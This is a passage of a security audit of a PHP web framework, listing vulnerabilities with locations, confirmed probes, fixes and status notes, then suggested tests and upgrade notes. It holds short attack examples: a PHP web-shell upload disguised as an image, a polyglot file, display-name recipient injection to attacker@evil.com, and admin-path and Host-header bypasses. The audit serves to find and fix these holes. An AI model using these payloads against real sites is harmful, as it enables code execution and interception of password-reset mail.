- `$key = env('STRIPE_KEY')` read in a rarely taken branch of a handler ends up in the page source.

**Confirmed:** the probe page contained
`"props":{"secret":"…sk_live_123","rows":[{"id":1,"password_hash":"…"}]}`.

**Fix:**
- Capture only the paths browser code reads (`$r['id']`).
- Or fail compilation on a non-scalar capture without an explicit opt-in.
- At minimum, add a warning to `docs/components.md`, which says nothing about this.

> **Fixed.** The browser compiler now works out which parts of each server value browser code reads
> (`$r['id']` in a loop, `count()`, `isset`), and the page gets only those (`ComponentContext::sendOnly()`). A
> read it doesn't recognise sends the value whole, never nothing. The report's example no longer sends
> `password_hash`. A secret a handler really reads still has to be sent; `docs/components.md` has a new
> "What reaches the browser" section. Tested in `tests/Feedback3CompilerTest.php`, including in Node.

## 15. Uploads keep the client's extension; raw multipart trusts the client's MIME (Medium)

**Where:** `src/Http/UploadedFile.php:190-196` (`store()`), `:57-70`, `:128-146`; `src/Http/Request.php:228`;
`src/Storage/Storage.php:57-59`.

**What's wrong:**
- `store()` appends the client's extension as given, and `validate()` ignores extensions unless
  `allowedExtensions` is passed.
- The raw-multipart path (PUT, and `App::handle`) builds files with `UploadedFile::fake()` from the client's
  `Content-Type`. Only the `$_FILES` path runs `finfo`.
- The default disk is `getcwd() . '/storage'` served at `/storage`. Under FPM or Apache the working directory
  is `public/`, so the default disk is inside the web root. *(code-read)*

**Confirmed:**
- `shell.php` declared as `image/png` passed `validate(allowedMimes: ['image/*'])` and was stored as
  `avatars/<rand>.php`.
- A `GIF89a<?php` polyglot named `x.phtml` was detected as `image/gif` and stored as `.phtml`.

**Fix:**
- Take the extension from the detected MIME type, or deny `php`, `phtml`, `phar`, `pht`, `phps`, `php3`–`8`,
  `htaccess`, `shtml`, and `svg`/`html` served inline.
- Run `finfo_buffer` on raw-multipart parts.
- Make the default root `<project>/storage`, outside `public/`.

> **Fixed.** Raw-multipart parts take their type from their bytes (`finfo_buffer`). `store()` picks the
> extension from the type and never keeps a server-executable or page-like one (`php*`, `phar`, `htaccess`,
> `html`, `svg`, `js`…). `image/*` no longer matches SVG. The default `local` disk moved from `public/` to
> `<project>/storage`, so `Storage::url()` on the default disk needs a public disk configured.

## 16. Signed tokens have no purpose or audience, and service tokens can be replayed (Medium)

**Where:** `src/Auth.php:212-231` and `:338-376`; `src/Service/ServiceAuth.php:112`;
`src/Service/Mesh.php:320-340`.

**What's wrong:**
1. With `useStatelessToken`, the payload of any `issueToken()` counts as the user. The docs recommend
   `issueToken` for password-reset and email-verification links, so a reset token logs you in.
2. Service tokens aren't bound to the target service, the function or the body. They can be replayed for
   60 seconds, a token minted for service A works on service B, and any holder of the shared key can claim
   any user and role.
3. `ServiceAuth` and `Mesh` fall back to `APP_KEY`, so service tokens and user tokens share a key.
4. The stateless user is just the token's payload: roles go stale and logout can't revoke it.

**Confirmed:**
- A `svc=reports` token was accepted by billing, the forged `user.role=admin` was passed on, and replaying it
  returned 200.
- A password-reset token made `Auth::check()` return true.

**Fix:**
- Add `typ` and `aud` claims that `verifyToken` requires.
- Put the target service and a hash of the function and body in Mesh tokens, with an optional `jti` cache.
- Never fall back to `APP_KEY` for service auth.

> **Partly fixed.** Tokens carry `typ` and, when given, `aud`, and `verifyToken` requires both;
> `useStatelessToken` accepts only `Auth::TOKEN_ACCESS`, so a reset token no longer signs anyone in. Service
> tokens are made by `ServiceAuth::issue()`, bound to the target service, a sha256 of the body and a `jti`, with
> an optional replay cache (`ServiceAuth::preventReplay()`).
> **Then fixed in full.**
> - **Per-service Ed25519 keys (optional).** A caller signs with its own `LYN_SERVICE_SIGNING_KEY`. A node
>   that lists `LYN_SERVICE_PUBLIC_KEYS=gateway:<key>,…` accepts only tokens signed by the key listed under
>   the token's `svc`, and refuses HMAC tokens. So a node that holds only public keys can't mint calls, and a
>   compromised caller can only sign as itself. `lyn service:keygen [name]` prints a key pair. Without these
>   variables, nothing changes.
> - **Revocation for stateless sign-ins.** `Auth::revokeToken()` revokes one token (every token now has a
>   `jti`), and `Auth::revokeUserTokens()` revokes every token of a user issued before the call, to the
>   microsecond (`iatu`). That way the token handed back right after a password change survives. Under
>   stateless auth, `logout()` revokes the current token and expires its cookie. The default store is files
>   on one host; `Auth::useRevocationStore()` takes a shared one (Redis, the database).
> - Tested in `tests/ServiceKeysAndRevocationTest.php`.
>
> **Remaining by design:**
> - A compromised caller can still sign as itself, claiming any user, to the nodes that list its key.
>   Receivers narrow this with their key list and `allowedServices`.
> - There is no mixed HMAC/Ed25519 mode, so keys roll out in one deploy.
> - Nodes don't recheck the revocation of the user a caller passes on, which leaves a 60-second window.
>
> Tokens issued before these changes have no `typ` and are refused.

## 17. Mail display names can inject extra recipients (Medium)

**Where:** `src/Mail/Message.php:309-315`, used by `HttpApiTransport.php:78`, `:117` and `:158`.

**What's wrong:**
- ASCII names are written raw as `name <email>`.
- CR and LF are blocked, but `,`, `<`, `>` and `"` are not.
- `->to('victim@site.com', 'Bob <attacker@evil.com>, Bob')` renders
  `To: Bob <attacker@evil.com>, Bob <victim@site.com>`.
- Postmark and Mailgun take that string as the recipient list, so the attacker gets a copy of the
  password-reset mail. A user-supplied name in From or Reply-To can be spoofed the same way.

**Fix:** write names as RFC 5322 quoted strings (escape `"` and `\`), or RFC 2047-encode any name that
contains specials.

> **Fixed.** Display names with specials become RFC 5322 quoted strings; non-ASCII names stay RFC 2047 encoded,
> split on whole characters. The HTTP API transports use the same formatting. Quoted-local-part addresses and
> header names with `:`, spaces or control characters are refused.

## 18. `//host/admin` and absolute-form URIs route as `/admin` (Medium)

> **Fixed** with #4. `//x/admin` is now redirected to `/x/admin` (404) instead of being served as `/admin`,
> so Lyn never serves a page at a path a front proxy sees differently. Absolute-form targets
> (`GET http://x/admin`) still route by their path, as HTTP/1.1 requires. A proxy forwarding those
> unchanged has to normalize them itself.

**Where:** `src/Http/App.php:144`, `:306`, `:353`; `src/Routing/Pages.php:42`.

**What's wrong:**
- Routing has the same `parse_url` problem as #4.
- `GET //anything/admin` or `GET http://x/admin` is served as `/admin`.
- A front proxy that guards `location /admin` sees `/anything/admin` and lets it through.

**Confirmed:** under `php -S`, a request for `//zzz/admin` returned the admin page.

**Fix:** the same as #4.

## 19. `#[Middleware]` on a server function sees a fake request and doesn't wrap the call (Medium)

**Where:** `src/Http/Attributes.php:45-63`.

**What's wrong:**
- The pipeline runs on `new Request('POST', '/_lyn/rpc', [], ['x-lyn-rpc' => '1'], '', [])`, with no
  cookies, `Authorization` header or body.
- `$next` is a stub that returns 200. The function runs only after the pipeline returns.
- So API-key or Bearer middleware always refuses, transaction or lock middleware doesn't cover the call, and
  the docs' `AuditLog` example (`docs/auth-and-middleware.md:159-190`) logs 200 for calls that fail.

**Confirmed:** the middleware saw `cookies=[]` and `body=""`, logged "after next: status 200", then the
function ran and the response was 500.

**Fix:** build the `Request` from the real request, and call the function inside `$next`.

Related gaps of the same kind:
- `App::handle` gives global middleware a `Request` without cookies (`App.php:156`).
- Page `#[Middleware]` gets no headers or cookies (`Pages.php:89`).
- An endpoint's `Request` has `uri` set to the route pattern (`/api/loans/{id}`), not the real URI
  (`Endpoints.php:97-108`).

> **Fixed.** Global, page, layout, endpoint and server-function middleware all get the real request (cookies,
> headers, body, URI). A server function now runs inside `$next` (`Attributes::callForRpc()`, called from
> `ServerRegistry::invoke`), and its middleware sees the error status when it throws. Tested in
> `tests/Feedback3HttpTest.php`; the test fails against the old call site.

## 20. Mass assignment is open by default (Medium)

**Where:** `src/Db/Model.php:30-33` (`$fillable = []`, `$guarded = ['id']`); `make:model` generates
`$fillable = []` (`src/Cli/AppScaffold.php:666`).

**What's wrong:** `User::create($req->all())` sets `is_admin`, `user_id`, `deleted_at` and timestamps. This is
documented (`docs/database.md:256`), but it's the unsafe default.

**Fix:** make `$guarded = ['*']` the default, or have the scaffold write an explicit `$fillable`.

> **Fixed.** The default is now `$guarded = ['*']`. A model with neither `$fillable` nor `$guarded` throws a
> `LogicException` naming it on `fill()`, `create()` and `update()`, as Laravel does; `$guarded = []` reopens
> it. No model in the examples depends on the old default.

## 21. `$model->{$input}` and `with($input)` can call `delete()` (Medium)

**Where:**
- `src/Db/Model.php:297-303`: `getAttribute` falls through to `$this->{$key}()`.
- `src/Db/ModelQuery.php:322-325`: `$sample->{$name}()` runs before the check that the result is a
  `Relation`.

**Attack:** `$post->{$req->field}` with `field=delete`, or `->with($req->include)` with `include=delete`,
deletes rows. `save`, `restore` and `forceDelete` can be reached the same way.

**Confirmed:** reading `$x->delete` deleted row 1. `with('delete')` deleted the first result and then threw
"must return a Relation".

**Fix:** check through reflection that the method's declared return type is `Relation` before calling it.

> **Fixed.** Only a public, non-static method with no required arguments that declares a `Relation` return
> type counts as a relation, in `getAttribute()` and in `with()`; `with()` throws for anything else. Untyped
> relation methods now read as null.

## 22. `integer|min:1|max:10` accepts the string `"999"` (Medium)

**Where:** `src/Validation/Validator.php:243-269`.

**What's wrong:**
- For strings, `min`, `max` and `between` compare length even when `integer` or `numeric` is in the rule
  list.
- Form and query input always arrives as strings.

**Confirmed:**
- `required|integer|min:1|max:10` accepted `"999"` and `"-5"`.
- `numeric|between:1,100` accepted `"5000"`.

**Fix:** compare the numeric value whenever `int`, `integer` or `numeric` is present.

> **Fixed.** With `int`, `integer`, `float` or `numeric`, `min`/`max`/`between` compare the number. A list
> satisfies size rules only with the `array` rule, so `required|min:8` no longer accepts eight `password[]=`.

## 23. If the Live transport is down, database writes throw after they have committed (Medium)

**Where:** `src/Db/Query.php:370-371`, `:442-447`, `:484-489` → `src/Live/Live.php:450-451`.

**What's wrong:**
- A Redis or Mercure publish error throws out of `insert`, `update` and `delete`.
- Outside a transaction the row has already changed, so the caller sees an error for a committed write.
- Inside `Db::transaction` the whole write rolls back, so a Redis outage takes writes down.

**Fix:** catch and log transport errors in `notifyTable`, and publish after commit (queue publishes while
`txDepth > 0`).

Also in Live:
- **Events from other processes go missing** *(code-read)*. The APCu cursor fast path (`Live.php:541-548`,
  `:627-634`) only knows about events the local web process published. Events from CLI queue workers, the
  scheduler or another host stay invisible for up to an hour, which breaks the documented `job:{id}` progress
  stream.
- **The documented `job:{id}` guard leaks every job.** It is `fn($user, $id) => $user !== null`
  (`docs/live.md:17`). Job ids are sequential, and the snapshot includes `result` and exception text, so any
  logged-in user can read any job. Jobs store no owner, so a correct guard can't be written. Add an `owner`
  field at dispatch and a ready-made guard.
- **`live()` ignores OR.** `where('id', 3)->orWhere('status', 'open')` subscribes only to `orders:3`, so the
  view goes stale (`Query.php:120-123`, `Live.php:358-371`).

> **Fixed.** `Live::notifyTable` never throws: failures are logged, or passed to `Live::onPublishFailure()`.
> The SQL transport writes its event in the same transaction (in a savepoint on PostgreSQL); Redis, Mercure and
> hub notifications wait until the transaction ends. Jobs can have an owner (`Queue::dispatch(..., owner:)`,
> also the `dispatch()` helper), with a ready-made `Queue::jobGuard()`; the docs examples use it.
> Rollbacks are exact too. The new `Db::afterCommit()` runs a callback after the outermost commit of
> `Db::transaction()`, and drops it if that transaction rolls back, or if the nested `Db::transaction()` it
> was registered in does. Live hands its held notifications to it, so a rolled-back write notifies nobody,
> and a committed one notifies right after the COMMIT instead of on the next notification. Only a
> transaction begun on the PDO directly, which Lyn can't follow, keeps the old hold-until-ended behaviour.
>
> The roster and kanban examples are fixed too. They dispatch jobs with `owner:`, guard `job:{id}` with
> `Queue::jobGuard()`, and answer 404 for another user's job page and export download. Before this,
> `/api/payroll/{id}/download` and `/api/exports/{id}/download` served any user's CSV. Their recent-jobs
> lists show only your own jobs. `TestingHarnessTest` and `KanbanShowcaseTest` cover this.

## 24. Invalid UTF-8 in island state makes the page return 500 (Medium)

**Where:** `src/Runtime/ComponentContext.php:282` and `:302` use `JSON_THROW_ON_ERROR` without
`JSON_INVALID_UTF8_SUBSTITUTE`. HTML escaping already substitutes bad bytes (`ENT_SUBSTITUTE`).

**What's wrong:** `GET /search?q=%FF` on a page that passes the query to an island returns 500. One stored bad
byte, or a `substr()` that cuts "Zoë" in half, breaks the page for every visitor.

**Confirmed:** the request returned 500 with `JsonException: Malformed UTF-8`.

**Fix:** add `JSON_INVALID_UTF8_SUBSTITUTE`.

> **Fixed.** Island state, props, `data-pe-s` and server-function results are encoded with
> `JSON_INVALID_UTF8_SUBSTITUTE`, so bad bytes reach the browser as U+FFFD, as the HTML already showed them.

## 25. Login response time reveals whether an account exists; hashes are never upgraded (Medium)

**Where:** `src/Auth.php:162` and `:124`.

**What's wrong:**
- For unknown users, the dummy `password_verify` uses a bcrypt cost-10 hash, while real hashes are Argon2id.
  Measured: about 45 ms versus about 112 ms.
- `attempt()` never calls `password_needs_rehash`, and nothing in `src/` does.

**Fix:** compute the dummy hash with `self::hash()` once per process, and rehash after a successful verify.

> **Fixed.** The dummy hash is made once per process with `Auth::hash()`, so an unknown user takes as long as a
> wrong password (old ratio about 0.4, now about 1). A stored hash with old settings is upgraded after a
> successful login (`Auth::needsRehash()`).

## 26. Other robustness and hardening gaps (Medium–Low)

Grouped by area. Each was confirmed unless marked *(code-read)*.

**HTTP and rendering**
- **No production error handler for pages.** `App::run` (`App.php:127-137`) catches nothing. With
  `display_errors=On`, a throwing page prints the message and stack trace with status 200 and no security
  headers (a probe printed `db password=hunter2`). Catch, log and render a generic 500. RPC and endpoint
  errors are already hidden correctly.
- **Large PUT multipart uploads are silently truncated** to 1 MB. `App::run` reads `maxBodyBytes + 1`; the
  endpoint's 50 MB limit checks the truncated length. A 3,000,000-byte PUT came back `{"size":1048420}`
  with 200.
- **Integral floats aren't range-checked.** `9223372036854775808.0` passes the `int` check and becomes
  `PHP_INT_MIN` with a warning (`ServerRegistry.php:542`, `:552`). Use `< 2**63`.
- **CORS caching.** `Cors` adds `Vary: Origin` with `+`, so it is dropped when the page already set
  `Vary: X-Lyn-Navigate`, and a cache can serve one origin's CORS headers to another.
- **Missing headers and a lax `Origin: null`.** There is no CSP or HSTS by default, and RPC accepts
  `Origin: null`. Safe today; treat `null` as cross-origin.
- **Mesh errors expose internal addresses.** Transport errors reach the browser with internal URLs even with
  debug off (`Mesh.php:377` → `ServerRegistry.php:307`).
- **Mesh guards see the client's spelling.** Mesh-forwarded calls pass the client's spelling of the function
  name to the guard (`ServerRegistry.php:302`), while matching is case-insensitive. A prefix guard can be
  bypassed with lowercase.

**Browser runtime and nav**
- **Sanitized `html=` content can mount islands.** It can carry `data-pe-id`, `data-pe-comp` and `data-pe-e`
  and get hydrated with another component's handlers (`lyn.js:910-918`). DOMPurify keeps `data-*`. Skip
  islands inside `html=` hosts.
- **`nav.js` never checks where a redirect ended up** (`:300-306`). Real browsers are saved only because
  `pushState` throws. Hover prefetch sends GETs to links like `/logout`.
- **A `%` in a link's fragment breaks navigation.** `decodeURIComponent` on `#100%` throws after the swap
  (`nav.js:318`).
- **Boolean values on string attributes render wrongly.** `aria-expanded={false}` is dropped,
  `spellcheck={false}` is dropped (so spell check stays on), and `draggable={true}` renders `""`
  (`Html.php:204`, `lyn.js:170`).
- **Arrays and style values aren't handled.** An array in a plain attribute renders `"Array"` with a warning.
  Style values aren't CSS-escaped, so `;` in a value adds declarations.
- **`Page::head()` takes raw HTML, and the docs build it by concatenation.** Add `Page::meta()`.

**Auth and sessions**
- **Guards fail open on falsy values.** Context and Studio guards deny only on `=== false`, so
  `guard: fn() => Auth::user()` lets guests in (`Context.php:155`, `:183`; `Studio.php:62`).
- **`#[Auth]` on a layout is ignored** (`Pages.php:86-91`). `#[Auth]` on a page doesn't protect the server
  functions its handlers call. That is in components.md but not in auth-and-middleware.md.
- **OAuth state handling.**
  - `OAuth::secretFor` reads `getenv('APP_KEY')` only (`OAuth.php:348`), so an `APP_KEY` set in `.env` is
    ignored and the state is signed with a hash of the client secret.
  - The state cookie lacks `Secure` (`:180`) and is never cleared.

  > **Fixed** (with #6). `secretFor` reads `Env::get('APP_KEY')`, so `.env` counts. The cookie is `Secure`
  > when the provider's `redirectUri` is https (`secureCookie:` still overrides). The new
  > `OAuth::clearStateCookie()` gives the Set-Cookie that removes it, and the docs' callback sends it. Both are
  > tested.
- **No clock-skew allowance** in `verifyToken` (`Auth.php:372`). With 60-second service tokens, a receiver
  more than 60 s ahead rejects every call.
- **Sessions may silently not persist.**
  - `Session::start` silently falls back to memory when headers were already sent, so a login looks
    successful but isn't saved.
  - In long-running workers (Octane, RoadRunner), every request shares one store, and `Auth`'s cached user is
    never reset. *(code-read)*
- **Cookie and Laravel gaps.**
  - The `Secure` cookie flag depends on detecting HTTPS, with no override for TLS-terminating proxies that
    don't send `X-Forwarded-Proto`.
  - Under Laravel, Lyn's `#[Auth]` reads Lyn's own session rather than Laravel's guard.
- **The profiler stores RPC passwords and SQL bindings in clear.** Arguments are positional, so the redaction
  by key name never matches (`Profiler.php:58-104`). Dev only.
- **Debug source maps embed the full `.lyn` source**, server code included (`SourceMap.php:83`). Dev only.

**Database and queue**
- **A huge page number gives a 500.** `?page=9223372036854775807` overflows to a float, giving a TypeError
  (`Query.php:350`, `ModelQuery.php:254`). Clamp it.
- **`count()` ignores DISTINCT and GROUP BY**, so `paginate` totals are wrong *(code-read)*.
- **Array values are bound as `"Array"`** with a warning. `required|min:8` accepts an 8-element array.
- **The `bool` cast stores the string `'false'` as 1** (`Model.php:665`).
- **PostgreSQL boolean defaults are emitted as `DEFAULT 1/0`**, which PostgreSQL rejects (`Table.php:289-291`)
  *(code-read)*.
- **Jobs can run twice.** A job that runs past its 60 s lease is re-reserved and runs twice at once, and the
  first worker then deletes the row without checking it still owns it (`Queue.php:240-265`, `:644`). Add
  `WHERE reserved_by = ?` and a heartbeat.
- **`uniqueKey` deduplication** is check-then-insert with no unique index; it races on PostgreSQL and MySQL
  *(code-read)*.
- **Redis replies get out of step after a timeout.** A read timeout leaves the socket open, so the next
  command reads the previous reply (`RedisTransport.php:206-219`). Close the socket on any read error.
- **Mercure keeps per-process state.** Its `$seq` and `$recent` reset on every FPM request, which breaks
  `Last-Event-ID` resume *(code-read)*.

**Validation, schedule, mail, storage**
- **Validator rule bugs.**
  - `uuid` rejects v6 and v7.
  - Rules after `regex:` are swallowed into the pattern.
  - `integer` accepts `"5\n"`.
  - `items.*.qty => required` passes when `items` is missing.
  - `mb_strlen` is used without a fallback while `ext-mbstring` is only suggested.
- **Cron day matching.** Day-of-month and day-of-week are ANDed rather than ORed as in Vixie cron, so
  `0 0 1 * 1` only runs on Mondays that fall on the 1st (`CronExpression.php:71-75`).
- **Cron and DST.** A 01:30 task runs twice on the fall-back day and is skipped on spring-forward
  (America/New_York).
- **Schedule overlap locks** live in the local temp directory, so they don't work across hosts, and the
  stale-lock check is racy.
- **Mail delivery gaps.**
  - With no mailer configured, Lyn falls back to `error_log` with the full message, so production reset links
    go to the log and are never sent (`Mailer.php:89`).
  - Mailgun drops attachments and Reply-To, and every HTTP transport drops custom headers.
- **S3 `list()` ignores `IsTruncated`** and stops at 1,000 keys.
- **`normalizeKey` keeps `..` segments** in public URLs.
- **`orderBy` accepts any valid column.** That isn't injectable, but `?sort=password_hash` leaks ordering.
  Document a column allowlist.

**Tooling**
- **One malformed LSP message stops the language server.** A parse error returns `null`, the same as EOF
  (`Lsp/Server.php:41-44`, `:144`), and analyzer exceptions aren't caught in the loop.
- **Remote UI installs come from a mutable branch** with no commit-SHA pin or checksum
  (`RemoteRegistry.php:350-400`). Resolve the branch to a SHA, show it, and record it in a lock file.

> **#26 status.**
>
> | Item | Status |
> |---|---|
> | Production error handler | Fixed: `App::run` logs and sends a generic 500 with security headers (rethrows in debug or `hot()`) |
> | PUT multipart truncated | Fixed: read up to `Endpoints::maxBodyBytes()` (50 MB for multipart), 413 above |
> | Integral floats | Fixed: `>= -2^63 && < 2^63` |
> | CORS `Vary` | Fixed: appended without duplicates, also for disallowed origins |
> | CSP/HSTS by default | Fixed: a baseline CSP (`base-uri 'self'; object-src 'none'; frame-ancestors 'self'`) that can't break a page, and HSTS on HTTPS requests only (new `Request::isSecure()`, trusting `X-Forwarded-Proto` only from trusted proxies). A script policy still needs nonces, left to the app |
> | `Origin: null` on RPC | Fixed: 403 |
> | Mesh errors, guard name | Fixed: generic unless debug; guards see the declared name |
> | `html=` content mounting islands | Fixed: `data-pe-html` marks the host; hydration (and hot reload) skip markers inside it |
> | `nav.js` redirect origin | Fixed: a cross-origin result is a full load |
> | `%` in a fragment | Fixed |
> | Booleans, arrays, style values in attributes | Fixed, server and browser alike |
> | `Page::meta()` | Added; the docs site still builds `Page::head()` from `base()`, a build-time setting |
> | Guards failing open | Fixed for Context, Studio and Live (`=== true`); `ServerRegistry`'s guard keeps "deny on false", its documented contract |
> | `#[Auth]` on a layout | Fixed: layout attributes run, outermost first |
> | OAuth state | Fixed with #6 |
> | Clock skew | Fixed: 30 s leeway, adjustable |
> | Sessions after output | Fixed: logged, and writes throw |
> | Secure session cookie | Fixed: `Session::secureCookie()`, `SESSION_SECURE_COOKIE` |
> | Profiler redaction | Fixed: positional args by parameter name, sensitive SQL bindings |
> | Debug source maps | Fixed: only the declarations the code came from |
> | Huge page numbers, `count()` with DISTINCT/GROUP BY, arrays as bindings, `bool` cast, PostgreSQL boolean defaults | Fixed |
> | Jobs running twice | Fixed: completion needs the same lease; `extendLease()` |
> | `uniqueKey` race | Fixed: a separate unique-key table (a unique index on a nullable column breaks on SQL Server) |
> | Redis replies out of step | Fixed: any read error closes the socket |
> | Mercure per-process state | Ids fixed (time-based); `$recent` stays per process, documented |
> | Validator rules | Fixed: uuid v1–8, `regex:` with `\|`, `\z` anchors, wildcard parents, mbstring fallback |
> | Cron day fields, DST | Fixed: Vixie semantics |
> | Schedule locks | Fixed: `flock`; cross-host needs a shared filesystem, documented |
> | Mail delivery gaps | Fixed: no mailer throws in production; headers, Reply-To and attachments reach every API |
> | S3 `list()`, `..` in keys | Fixed: pagination; `..` throws |
> | `orderBy` with any column | Documented: `docs/database.md` shows a `?sort=` allowlist |
> | LSP stops on a bad message | Fixed: JSON-RPC errors, keeps serving |
> | Remote installs from a branch | Fixed: pinned to a commit, `lyn-ui.lock.json`, Studio installs what it listed |

### Doc errors found along the way

| Doc | Problem | Fix | Status |
|---|---|---|---|
| `docs/snippets.md` | `Auth::attempt($email, $password)` is a TypeError | Use the real signature | Fixed |
| `docs/snippets.md` | `#[Auth(role: 'admin')]` throws an Error (500) | Use the attribute's real arguments | Fixed |
| `docs/auth-and-middleware.md:198` | `Auth::define()` doesn't exist | It's `defineGate()` | Fixed (README too) |
| `docs/auth-and-middleware.md:269` | `Response::redirect('/')` doesn't exist | Use the real redirect API | Fixed |
| `docs/auth-and-middleware.md:139` | Says the rate-limit directory is only needed for multi-worker setups | See #7 | Fixed |
| `docs/live.md:17` | The `job:{id}` guard example lets any user read any job | See #23 | Fixed |
| `docs/endpoints.md:63-64` | Says other sites can't post to endpoints | Not true for `Request` and `UploadedFile` endpoints; see #12 | Fixed |
| `docs/context.md:105-122` | `Context::serverOnly()`, `allow()` and `guard()` don't exist (found while fixing) | They're arguments of `set()`/`define()` | Fixed |

---

## What is solid

These were checked and held up; most have tests:
- **RPC CSRF:**
  - POST only, with exactly `application/json`, `X-Lyn-Rpc: 1`, `Sec-Fetch-Site` same-origin or none, and
    Origin checked against Host.
  - The body is limited to 1 MB with JSON depth 64.
  - Large integers stay strings, batches hold at most 100 calls, and malformed input gets a 400.
- **No arbitrary calls:** a client can't name an arbitrary function. Names are regex-checked, only functions
  that some handler calls can be loaded, and arguments are strictly type-checked. No island state is sent
  back or trusted.
- **Escaping:**
  - Server text and attributes always go through `htmlspecialchars(ENT_QUOTES|ENT_SUBSTITUTE)` and are always
    double-quoted.
  - Spread attributes are rejected, so tag and attribute names are fixed at compile time.
  - State JSON uses `JSON_HEX_*`, and inline scripts escape `</script` and `<!--`.
- **Generated code:** PHP literals use `var_export` and JS literals use `json_encode`. A probe with quotes,
  backticks, `${}`, `*/`, `?>`, `</script>`, U+2028 and emoji rendered the same on the server and in the
  browser.
- **Query builder:**
  - Identifiers are validated and quoted, operators and sort directions are allowlisted, and every value is
    bound.
  - Emulated prepares are off, and `IN ()` is handled.
  - Nested transactions use savepoints.
- **Passwords and sessions:**
  - Passwords use Argon2id.
  - Login calls `session_regenerate_id(true)` and rotates the CSRF token.
  - Cookies are HttpOnly and SameSite=Lax, with strict mode on.
  - Every secret comparison uses `hash_equals`.
- **OAuth flow:** state is 24 random bytes, signed and bound to the provider, PKCE uses S256, and the redirect
  URI is fixed by configuration.
- **Storage and S3:**
  - `LocalDisk` rejects `..`, backslashes, NUL bytes and absolute paths, and writes atomically.
  - Signed URLs use an HMAC.
  - S3 SigV4 matches the AWS reference vectors.
- **Other subsystems:**
  - Redis commands are length-prefixed, so CRLF can't inject commands.
  - Mail headers reject CR, LF and NUL.
  - Queue payloads are JSON, never `unserialize`.
  - Live guards deny by default and are checked on every poll.
  - The cron parser rejects `*/0` and out-of-range values.
  - `nav.js` skips `javascript:`, `data:`, `blob:` and cross-origin links.
- **Line coverage** is high for a framework this size: 100% on the parser, emitter and runtime core.

---

## Suggested order

1. **This week, before anyone runs `lyn serve` on a network:**
   - #1: gate every Studio API request, GETs included.
   - #2: check the Host header.
   - #3: refuse non-loopback Studio without a guard; no Studio in production.
2. **Before the next release:**
   - #4 and #18 (path parsing), #5 (prototype pollution), #6 (OAuth emails), #7 (rate limit storage).
   - #8 (STARTTLS), #9 (`$guarded`), #10 (isolated-node auth), #12 (endpoint CSRF), #13 (URL schemes),
     #24 (UTF-8).
3. **Next:**
   - #11 with a MySQL and PostgreSQL CI job.
   - #14 (capture only what's read), #15 (upload extensions), #16 (token `typ`/`aud`), #19 (real middleware
     request), then the rest of #20–#26.
4. **Testing infrastructure:**
   - Add `live.js` to coverage.
   - Fix `LspTest` under `phpdbg`.
   - Add a `tests.yml` with a PHP 8.2–8.5 matrix and a `--min` coverage gate.
   - Add a `php -S` multi-request test harness, which #7, #23 and the session code need.

### Tests to add (one per finding)

Each line is a test that fails today and should pass after the fix:

- **Studio:**
  - GET `ui/remote/demo` with `sec-fetch-site: cross-site` → 403.
  - Any Studio request with `Host: evil.test` → 403.
- **Routing:** `GET //a//evil.com/` → no `Location` starting with `//`; `GET //x/admin` → 404.
- **Runtime:** a handler doing `$m['__proto__']['x'] = 1` leaves `({}).x === undefined`.
- **OAuth:** a GitHub profile with only unverified emails → `email === null`.
- **Rate limit:** `#[RateLimit(max: 2)]` over three `php -S` requests → the third gets 429.
- **SMTP:** a server without STARTTLS and `encryption: 'tls'` → throws before AUTH.
- **ORM:**
  - `create([' is_admin' => 1])` and `create(['IS_ADMIN' => 1])` → `is_admin` stays 0.
  - `$m->{'delete'}` and `with('delete')` → throw, and no row is deleted.
- **Mesh:**
  - An isolated node with only `APP_KEY` set, called unsigned → 401.
  - A token minted for service A, sent to service B → 401.
- **Endpoints:** a `text/plain` POST to a `Request` endpoint with `Sec-Fetch-Site: cross-site` → 403.
- **URL schemes:**
  - `<a href={$u}>` with `javascript:` → `about:blank`.
  - `__lyn.navigate('javascript:…')` → no `location` call.
- **Captures:** a component capturing `$rows` → only `id` is in the page.
- **Uploads:** `store()` of `x.php` with `image/png` → no `.php` file written.
- **Tokens:** a reset token used as a stateless login → `check()` is false.
- **Mail:** a display name containing `<a@b>,` → a single recipient.
- **Middleware:** server-function middleware sees the real cookies, and an exception inside `$next` reaches
  it.
- **Validation:** `integer|max:10` with `"999"` → fails.
- **Live:** a transport that throws → `update()` still succeeds.
- **Rendering:** `?q=%FF` passed to an island → 200 with U+FFFD.
- **Login timing:** an unknown user's login takes within 20% of a known user's.

---

## Upgrade notes (changes from these fixes that apps will notice)

- **Mass assignment:** a model with neither `$fillable` nor `$guarded` throws on `fill()`/`create()`/`update()`.
- **Relations** must declare a `Relation` return type.
- **`where('col', [...])`** and any array binding throw; use `whereIn()`.
- **Tokens** issued before this change (no `typ`) are refused, reset links included; `useStatelessToken`
  needs `type: Auth::TOKEN_ACCESS`.
- **Service nodes** without `INTERNAL_SERVICE_KEY` refuse every call.
- **Guards** (Context, Studio, Live) must return exactly `true`.
- **OAuth:** `$profile->email` is null unless the provider verified it; the address is in `unverifiedEmail`.
- **SMTP** with the default `tls` throws when the server doesn't offer STARTTLS (Mailpit: `encryption: 'none'`).
- **No mailer configured** throws in production.
- **Uploads:** stored extensions follow the detected type; SVG must be allowed explicitly; the default disk
  is `<project>/storage`, not `public/`.
- **Endpoints** refuse cross-site form and multipart posts; RPC refuses `Origin: null`.
- **`hot()`/`studio()`** throw under `APP_ENV=production`.
- **URLs:** `javascript:` and custom schemes render `about:blank`; `navigate()` refuses them.
- **Markup:** `html=` hosts carry `data-pe-html`; `aria-*={false}` renders `"false"`; arrays in attributes
  become lists; `onclick={...}` on an element is a compile error (write `onClick`).
- **Cron:** day-of-month and day-of-week are ORed when both are set.
- **Queue/Live:** a new `_lyn_job_unique_keys` table and `owner` columns are added on first use.
